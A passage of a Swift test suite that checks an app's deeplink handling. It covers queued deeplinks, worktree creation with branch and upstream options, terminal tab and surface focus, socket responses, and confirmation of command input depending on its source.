    await store.receive(\.deeplink)
    await store.receive(\.repositories.selectWorktree)
  }

  @Test(.dependencies) func deeplinkReceivedWithUnknownURLShowsAlert() async {
    let worktree = makeWorktree()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0[DeeplinkClient.self] = .liveValue
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReceived(URL(string: "https://example.com")!))
    // Non-supacode scheme is silently ignored (debug log only, no alert).
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func deeplinkReceivedWithUnrecognizedHostShowsAlert() async {
    let worktree = makeWorktree()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0[DeeplinkClient.self] = .liveValue
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReceived(URL(string: "supacode://unknown-host")!))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  // MARK: - repositoriesLoaded flush.

  @Test(.dependencies) func deeplinkQueuedBeforeLoadAndFlushedOnRepositoriesLoaded() async {
    let worktree = makeWorktree()
    let repository = makeRepository(worktree: worktree)
    var repositories = RepositoriesFeature.State()
    repositories.repositories = [repository]
    repositories.selection = .worktree(worktree.id)
    repositories.isInitialLoadComplete = false
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      let worktreeID = worktree.id
      $0[DeeplinkClient.self].parse = { _ in .worktree(id: worktreeID, action: .select) }
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReceived(URL(string: "supacode://worktree/x")!)) {
      $0.pendingDeeplinks = [.worktree(id: worktree.id, action: .select)]
    }

    // Flush via repositoriesLoaded instead of repositoriesChanged delegate.
    await store.send(.repositories(.repositoriesLoaded([repository], failures: [], roots: [], animated: false))) {
      $0.pendingDeeplinks = []
    }
    await store.receive(\.deeplink)
    await store.receive(\.repositories.selectWorktree)
  }

  // MARK: - openRepositoriesFinished flush.

  @Test(.dependencies) func deeplinkQueuedBeforeLoadAndFlushedOnOpenRepositoriesFinished() async {
    let worktree = makeWorktree()
    let repository = makeRepository(worktree: worktree)
    var repositories = RepositoriesFeature.State()
    repositories.repositories = [repository]
    repositories.selection = .worktree(worktree.id)
    repositories.isInitialLoadComplete = false
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      let worktreeID = worktree.id
      $0[DeeplinkClient.self].parse = { _ in .worktree(id: worktreeID, action: .select) }
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReceived(URL(string: "supacode://worktree/x")!)) {
      $0.pendingDeeplinks = [.worktree(id: worktree.id, action: .select)]
    }

    // Flush via openRepositoriesFinished instead of repositoriesLoaded or repositoriesChanged.
    await store.send(
      .repositories(.openRepositoriesFinished([repository], failures: [], invalidRoots: [], roots: []))
    ) {
      $0.pendingDeeplinks = []
    }
    await store.receive(\.deeplink)
    await store.receive(\.repositories.selectWorktree)
  }

  // MARK: - repoWorktreeNew with branch through store.

  @Test(.dependencies) func repoWorktreeNewWithBranchDeeplink() async {
    let worktree = makeWorktree()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: "feature-x",
          baseRef: "main",
          fetchOrigin: true,
          worktreeName: nil,
          worktreePath: nil
        ), source: .socket
      )
    )
    await store.receive(\.repositories.createWorktreeInRepository)
    await store.finish()
  }

  @Test(.dependencies) func repoWorktreeNewThreadsReuseExistingBranch() async {
    let checkedBranch = LockIsolated<String?>(nil)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: makeWorktree()),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in ["feature-x"] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.branchAvailability = { branch, _ in
        checkedBranch.setValue(branch)
        return .checkedOut(worktreePath: "/tmp/elsewhere/feature-x")
      }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(reuseDeeplink(branch: "feature-x"), source: .socket))
    await store.receive(\.repositories.createRandomWorktreeFailed)
    await store.finish()

    #expect(checkedBranch.value == "feature-x")
    #expect(store.state.repositories.messages.first?.detail?.contains("already checked out") == true)
  }

  @Test(.dependencies, arguments: [nil, "", "  "])
  func reuseWithoutABranchIsRefused(_ branch: String?) async {
    let store = makeStore(worktree: makeWorktree())

    await store.send(.deeplink(reuseDeeplink(branch: branch)))
    await store.finish()

    #expect(store.state.repositories.messages.last?.title == "Branch name required")
    #expect(store.state.repositories.pendingWorktrees.isEmpty)
  }

  @Test(.dependencies) func reuseInARemoteRepositoryIsRefused() async {
    var repositories = makeRepositoriesState(worktree: makeWorktree())
    let repository = Repository(
      id: "/tmp/repo", rootURL: URL(fileURLWithPath: "/tmp/repo"), name: "repo", worktrees: [],
      host: RemoteHost(alias: "devbox"))
    repositories.repositories = [repository]
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: SettingsFeature.State())
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(reuseDeeplink(branch: "feature-x", in: repository.id)))
    await store.finish()

    #expect(store.state.repositories.messages.last?.title == "Unable to reuse branch")
  }

  private func reuseDeeplink(branch: String?, in repositoryID: Repository.ID = "/tmp/repo") -> Deeplink {
    .repoWorktreeNew(
      repositoryID: repositoryID, branch: branch, baseRef: nil, fetchOrigin: false,
      worktreeName: nil, worktreePath: nil, reuseExistingBranch: true)
  }

  @Test(.dependencies) func repoWorktreeNewForwardsNameAndLocationToStream() async {
    let worktree = makeWorktree()
    let createdWorktree = makeWorktree()
    let observedDirectoryOverride = LockIsolated<URL?>(nil)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in [] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.isBareRepository = { _ in false }
      $0.gitClient.automaticWorktreeBaseRef = { _ in "origin/main" }
      $0.gitClient.ignoredFileCount = { _ in 0 }
      $0.gitClient.untrackedFileCount = { _ in 0 }
      $0.gitClient.createWorktreeStream = { _, _, _, _, _, _, directoryOverride in
        observedDirectoryOverride.withValue { $0 = directoryOverride }
        return AsyncThrowingStream { continuation in
          continuation.yield(.finished(createdWorktree))
          continuation.finish()
        }
      }
      $0.gitClient.worktrees = { _ in [createdWorktree] }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: "feature/foo",
          baseRef: "main",
          fetchOrigin: false,
          worktreeName: "feature_foo",
          worktreePath: "/tmp/elsewhere"
        ), source: .socket
      )
    )
    await store.finish()

    #expect(
      observedDirectoryOverride.value
        == URL(filePath: "/tmp/elsewhere/feature_foo", directoryHint: .isDirectory).standardizedFileURL)
  }

  @Test(.dependencies) func repoWorktreeNewSetsUpstreamAfterCreation() async {
    let worktree = makeWorktree()
    let createdWorktree = makeWorktree()
    struct SetUpstreamInvocation {
      let branch: String
      let upstream: String
      let root: URL
    }
    let observedSetUpstream = LockIsolated<SetUpstreamInvocation?>(nil)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in [] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.isBareRepository = { _ in false }
      $0.gitClient.automaticWorktreeBaseRef = { _ in "origin/main" }
      $0.gitClient.ignoredFileCount = { _ in 0 }
      $0.gitClient.untrackedFileCount = { _ in 0 }
      $0.gitClient.upstreamBranchExists = { _, _ in true }
      $0.gitClient.setUpstreamBranch = { branch, upstream, root in
        observedSetUpstream.withValue { $0 = SetUpstreamInvocation(branch: branch, upstream: upstream, root: root) }
      }
      $0.gitClient.createWorktreeStream = { _, _, _, _, _, _, _ in
        AsyncThrowingStream { continuation in
          continuation.yield(.finished(createdWorktree))
          continuation.finish()
        }
      }
      $0.gitClient.worktrees = { _ in [createdWorktree] }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: "feature-x",
          baseRef: "origin/feature-x",
          upstream: "origin/feature-x",
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil
        ), source: .socket
      )
    )
    await store.receive(\.repositories.createRandomWorktreeSucceeded)
    await store.finish()

    #expect(observedSetUpstream.value?.branch == "feature-x")
    #expect(observedSetUpstream.value?.upstream == "origin/feature-x")
    #expect(observedSetUpstream.value?.root == URL(fileURLWithPath: "/tmp/repo"))
  }

  @Test(.dependencies) func repoWorktreeNewWithDeadUpstreamFailsBeforeCreation() async {
    let worktree = makeWorktree()
    let streamStarted = LockIsolated(false)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in [] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.isBareRepository = { _ in false }
      $0.gitClient.automaticWorktreeBaseRef = { _ in "origin/main" }
      $0.gitClient.ignoredFileCount = { _ in 0 }
      $0.gitClient.untrackedFileCount = { _ in 0 }
      $0.gitClient.upstreamBranchExists = { _, _ in false }
      $0.gitClient.createWorktreeStream = { _, _, _, _, _, _, _ in
        streamStarted.setValue(true)
        return AsyncThrowingStream { $0.finish() }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: "feature-x",
          baseRef: nil,
          upstream: "origin/gone",
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil
        ), source: .socket
      )
    )
    await store.receive(\.repositories.createRandomWorktreeFailed)
    await store.finish()

    #expect(!streamStarted.value)
  }

  @Test(.dependencies) func repoWorktreeNewWithoutBranchStillSetsUpstream() async {
    let worktree = makeWorktree()
    let createdWorktree = makeWorktree()
    let observedUpstream = LockIsolated<String?>(nil)
    @Shared(.settingsFile) var settingsFile
    $settingsFile.withLock { $0.global.promptForWorktreeCreation = false }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in [] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.isBareRepository = { _ in false }
      $0.gitClient.automaticWorktreeBaseRef = { _ in "origin/main" }
      $0.gitClient.ignoredFileCount = { _ in 0 }
      $0.gitClient.untrackedFileCount = { _ in 0 }
      $0.gitClient.upstreamBranchExists = { _, _ in true }
      $0.gitClient.setUpstreamBranch = { _, upstream, _ in
        observedUpstream.setValue(upstream)
      }
      $0.gitClient.createWorktreeStream = { _, _, _, _, _, _, _ in
        AsyncThrowingStream { continuation in
          continuation.yield(.finished(createdWorktree))
          continuation.finish()
        }
      }
      $0.gitClient.worktrees = { _ in [createdWorktree] }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: nil,
          baseRef: nil,
          upstream: "origin/feature-x",
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil
        ), source: .socket
      )
    )
    await store.receive(\.repositories.createRandomWorktreeSucceeded)
    await store.finish()

    #expect(observedUpstream.value == "origin/feature-x")
  }

  @Test(.dependencies) func repoWorktreeNewWithEmptyUpstreamUnsetsTracking() async {
    let worktree = makeWorktree()
    let createdWorktree = makeWorktree()
    let observedUnset = LockIsolated<String?>(nil)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in [] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.isBareRepository = { _ in false }
      $0.gitClient.automaticWorktreeBaseRef = { _ in "origin/main" }
      $0.gitClient.ignoredFileCount = { _ in 0 }
      $0.gitClient.untrackedFileCount = { _ in 0 }
      $0.gitClient.unsetUpstreamBranch = { branch, _ in
        observedUnset.setValue(branch)
      }
      $0.gitClient.createWorktreeStream = { _, _, _, _, _, _, _ in
        AsyncThrowingStream { continuation in
          continuation.yield(.finished(createdWorktree))
          continuation.finish()
        }
      }
      $0.gitClient.worktrees = { _ in [createdWorktree] }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: "feature-x",
          baseRef: nil,
          upstream: "",
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil
        ), source: .socket
      )
    )
    await store.receive(\.repositories.createRandomWorktreeSucceeded)
    await store.finish()

    #expect(observedUnset.value == "feature-x")
  }

  @Test(.dependencies) func repoWorktreeNewWithPinLandsWorktreePinned() async {
    // End-to-end deeplink chain: `pin=true` pre-pins the pending row and the
    // created worktree ends in the persisted `.pinned` bucket.
    let worktree = makeWorktree()
    let createdWorktree = makeWorktree(id: "/tmp/repo/feature-x", name: "feature-x")
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.uuid = .incrementing
      $0.gitClient.localBranchNames = { _ in [] }
      $0.gitClient.isValidBranchName = { _, _ in true }
      $0.gitClient.isBareRepository = { _ in false }
      $0.gitClient.automaticWorktreeBaseRef = { _ in "origin/main" }
      $0.gitClient.ignoredFileCount = { _ in 0 }
      $0.gitClient.untrackedFileCount = { _ in 0 }
      $0.gitClient.createWorktreeStream = { _, _, _, _, _, _, _ in
        AsyncThrowingStream { continuation in
          continuation.yield(.finished(createdWorktree))
          continuation.finish()
        }
      }
      $0.gitClient.worktrees = { _ in [createdWorktree] }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: "feature-x",
          baseRef: nil,
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil,
          pin: true
        ), source: .socket
      )
    )
    await store.receive(\.repositories.createRandomWorktreeSucceeded)
    await store.finish()

    let section = store.state.repositories.sidebar.sections["/tmp/repo"]
    #expect(section?.buckets[.pinned]?.items[createdWorktree.id] != nil)
    #expect(store.state.repositories.sidebarItems[id: createdWorktree.id]?.isPinned == true)
  }

  @Test(.dependencies) func repoWorktreeNewWithUnknownRepoShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/nonexistent",
          branch: nil,
          baseRef: nil,
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil
        )))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  // MARK: - Surface focus without input.

  @Test(.dependencies) func surfaceFocusWithoutInputSendsTerminalCommand() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in true }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .surface(tabID: tabUUID, surfaceID: surfaceUUID, input: nil))))
    #expect(store.state.deeplinkInputConfirmation == nil)
    let hasFocus = sent.value.contains(where: {
      if case .focusSurface = $0 { return true }
      return false
    })
    #expect(hasFocus)
  }

  // MARK: - Tab/surface not found alerts.

  @Test(.dependencies) func tabNotFoundShowsAlert() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.tabExists = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tab(tabID: tabUUID))))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func surfaceNotFoundShowsAlert() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in false }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .surface(tabID: tabUUID, surfaceID: surfaceUUID, input: nil))))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func surfaceWithInputValidatesBeforeConfirmation() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in false }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in false }
    }
    store.exhaustivity = .off

    // Surface doesn't exist — should show "not found" alert, not input confirmation.
    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .surface(tabID: tabUUID, surfaceID: surfaceUUID, input: "echo test"))))
    #expect(!store.state.repositories.messages.isEmpty)
    #expect(store.state.deeplinkInputConfirmation == nil)
  }

  // MARK: - Socket source with responseFD.

  @Test(.dependencies) func socketDeeplinkSuccessSendsOkResponse() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }

    await store.send(.deeplink(.worktree(id: worktree.id, action: .select), source: .socket, responseFD: writeFD))
    await store.receive(\.repositories.selectWorktree)
    // Drain the response effect.
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == true)
  }

  @Test(.dependencies) func socketDeeplinkUnknownWorktreeSendsErrorResponse() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }

    await store.send(.deeplink(.worktree(id: "/nonexistent", action: .select), source: .socket, responseFD: writeFD))
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == false)
    #expect((response?["error"] as? String)?.isEmpty == false)
  }

  @Test(.dependencies) func socketDeeplinkBeforeLoadSendsStillLoadingError() async {
    let worktree = makeWorktree()
    let repository = makeRepository(worktree: worktree)
    var repositories = RepositoriesFeature.State()
    repositories.repositories = [repository]
    repositories.isInitialLoadComplete = false
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      let worktreeID = worktree.id
      $0[DeeplinkClient.self].parse = { _ in .worktree(id: worktreeID, action: .select) }
    }
    store.exhaustivity = .off
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }

    await store.send(.deeplinkReceived(URL(string: "supacode://worktree/x")!, source: .socket, responseFD: writeFD))
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == false)
    #expect((response?["error"] as? String)?.contains("loading") == true)
  }

  @Test(.dependencies) func socketDeeplinkConfirmationStoresFD() async {
    let worktree = makeWorktree()
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .never
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "echo test", id: nil)),
        source: .socket,
        responseFD: 42,
        timeoutSeconds: 0
      )
    )
    #expect(store.state.deeplinkInputConfirmation?.responseFD == 42)
  }

  @Test(.dependencies) func socketDeeplinkSupersededConfirmationClosesOldFD() async {
    let worktree = makeWorktree()
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .never
    let (oldReadFD, oldWriteFD) = makePipe()
    defer { close(oldReadFD) }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    // First command opens a confirmation dialog with the old FD.
    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "echo first", id: nil)),
        source: .socket,
        responseFD: oldWriteFD,
        timeoutSeconds: 0
      )
    )
    #expect(store.state.deeplinkInputConfirmation?.responseFD == oldWriteFD)

    // Second command supersedes — old FD should receive an error.
    let (newReadFD, newWriteFD) = makePipe()
    defer {
      close(newReadFD)
      close(newWriteFD)
    }
    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "echo second", id: nil)),
        source: .socket,
        responseFD: newWriteFD,
        timeoutSeconds: 0
      )
    )
    await store.finish()

    // The old FD should have been closed with a superseded error.
    let oldResponse = readPipeJSON(oldReadFD)
    #expect(oldResponse?["ok"] as? Bool == false)
    #expect((oldResponse?["error"] as? String)?.contains("Superseded") == true)

    // The new FD is stored in the confirmation.
    #expect(store.state.deeplinkInputConfirmation?.responseFD == newWriteFD)
  }

  @Test(.dependencies) func socketDeeplinkCancelSendsErrorResponse() async {
    let worktree = makeWorktree()
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command("echo hello"),
      action: .tabNew(input: "echo hello", id: nil),
      responseFD: writeFD,
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplinkInputConfirmation(.presented(.delegate(.cancel)))) {
      $0.deeplinkInputConfirmation = nil
    }
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == false)
    #expect(response?["error"] as? String == "Cancelled by user.")
  }

  @Test(.dependencies) func socketDeeplinkConfirmSendsOkResponse() async {
    let worktree = makeWorktree()
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command("echo hello"),
      action: .tabNew(input: "echo hello", id: nil),
      responseFD: writeFD,
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { _ in }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplinkInputConfirmation(
        .presented(
          .delegate(
            .confirm))
      )
    ) {
      $0.deeplinkInputConfirmation = nil
    }
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == true)
  }

  @Test(.dependencies) func cliOnlyPolicyBypassesConfirmationForSocket() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "echo test", id: nil)),
        source: .socket
      )
    )
    #expect(store.state.deeplinkInputConfirmation == nil)
    #expect(
      sent.value.contains(
        .createTabWithInput(worktree, input: "echo test", runSetupScriptIfNew: false, id: nil)
      )
    )
  }

  @Test(.dependencies) func cliOnlyPolicyRequiresConfirmationForURLScheme() async {
    let worktree = makeWorktree()
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "echo test", id: nil)),
        source: .urlScheme
      )
    )
    #expect(store.state.deeplinkInputConfirmation != nil)
  }

  // MARK: - Helpers.

  private func makeWorktree(
    id: String = "/tmp/repo/wt-1",
    name: String = "wt-1"
  ) -> Worktree {
    Worktree(
      id: WorktreeID(id),
      name: name,
      detail: "detail",
      workingDirectory: URL(fileURLWithPath: id),
      repositoryRootURL: URL(fileURLWithPath: "/tmp/repo"),
    )
  }

  private func makeRepository(worktree: Worktree) -> Repository {
    Repository(
      id: "/tmp/repo",
      rootURL: URL(fileURLWithPath: "/tmp/repo"),
      name: "repo",
      worktrees: [worktree],
    )
  }

  /// Seeds a `.run`-kind script into the worktree's repository settings so the
  /// storage-backed primary-script lookup resolves.
  @discardableResult
  private func seedRunScript(for worktree: Worktree, command: String) -> ScriptDefinition {
    let definition = ScriptDefinition(
      id: UUID(uuidString: "00000000-0000-0000-0000-0000000000AA")!,
      kind: .run,
      command: command
    )
    @Shared(.repositorySettings(worktree.repositoryRootURL, host: worktree.host)) var settings
    $settings.withLock { $0.scripts = [definition] }
    return definition
  }

  /// State holding both worktrees with `selected` selected, so a background action
  /// on the other one can be shown not to move the selection.
  private func makeRepositoriesState(
    worktrees: IdentifiedArrayOf<Worktree>,
    selected: Worktree
  ) -> RepositoriesFeature.State {
    var repositoriesState = RepositoriesFeature.State()
    repositoriesState.repositories = [
      Repository(
        id: "/tmp/repo",
        rootURL: URL(fileURLWithPath: "/tmp/repo"),
        name: "repo",
        worktrees: worktrees,
      )
    ]
    repositoriesState.selection = .worktree(selected.id)
    repositoriesState.isInitialLoadComplete = true
    return repositoriesState
  }

  private func makeRepositoriesState(worktree: Worktree) -> RepositoriesFeature.State {
    let repository = makeRepository(worktree: worktree)
    var repositoriesState = RepositoriesFeature.State()
    repositoriesState.repositories = [repository]
    repositoriesState.selection = .worktree(worktree.id)
    repositoriesState.isInitialLoadComplete = true
    return repositoriesState
  }

  /// `@Shared(.repositorySettings)` is process-global and keyed by root URL, so a
  /// prior test can leave a non-empty archive script that would divert the archive
  /// into the blocking-script path. Reset it so the flow runs straight to apply.
  private func clearArchiveScript(for worktree: Worktree) {
    @Shared(.repositorySettings(worktree.repositoryRootURL, host: worktree.host)) var settings
    $settings.withLock { $0.archiveScript = "" }
  }

  private func makeMergedPullRequest() -> ForgePullRequest {
    ForgePullRequest(
      number: 1,
      title: "PR",
      state: .merged,
      additions: 0,
      deletions: 0,
      isDraft: false,
      reviewDecision: nil,
      mergeable: nil,
      mergeStateStatus: nil,
      updatedAt: nil,
      mergedAt: nil,
      url: "https://example.com/pull/1",
      headRefName: nil,
      baseRefName: "main",
      commitsCount: 1,
      authorLogin: "khoi",
      statusCheckRollup: nil,
      mergeQueueEntry: nil
    )
  }

  /// Store whose sidebar has `worktree` seeded into the `.pinned` bucket with
  /// the given item payload, so appearance deeplink tests can assert title / color
  /// preservation end to end. Returns the owning repository ID for lookups.
  private func makeStoreWithSidebarItem(
    worktree: Worktree,
    item: SidebarState.Item
  ) -> (TestStoreOf<AppFeature>, Repository.ID) {
    var repositories = makeRepositoriesState(worktree: worktree)
    let repositoryID = makeRepository(worktree: worktree).id
    repositories.$sidebar.withLock { sidebar in
      sidebar.sections[repositoryID, default: .init()]
        .buckets[.pinned, default: .init()]
        .items[worktree.id] = item
    }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off
    return (store, repositoryID)
  }

  private func makeStore(
    worktree: Worktree, policy: AutomatedActionPolicy = .cliOnly, hasRow: Bool = false,
    running: ScriptDefinition? = nil, twin: String? = nil
  ) -> TestStoreOf<AppFeature> {
    var repositories = makeRepositoriesState(worktree: worktree)
    if let twin {
      repositories.repositories.append(
        Repository(id: RepositoryID(twin), rootURL: URL(filePath: twin), name: "repo", worktrees: []))
    }
    if hasRow { repositories.reconcileSidebarForTesting() }
    if let running {
      repositories.sidebarItems[id: worktree.id]?.runningScripts[id: running.id] =
        .init(id: running.id, tint: running.resolvedTintColor, name: "As launched")
    }
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = policy
    // As `repositoriesChanged` sends them: the settings open no page of a repository they do not know.
    settings.repositorySummaries = repositories.repositories.map {
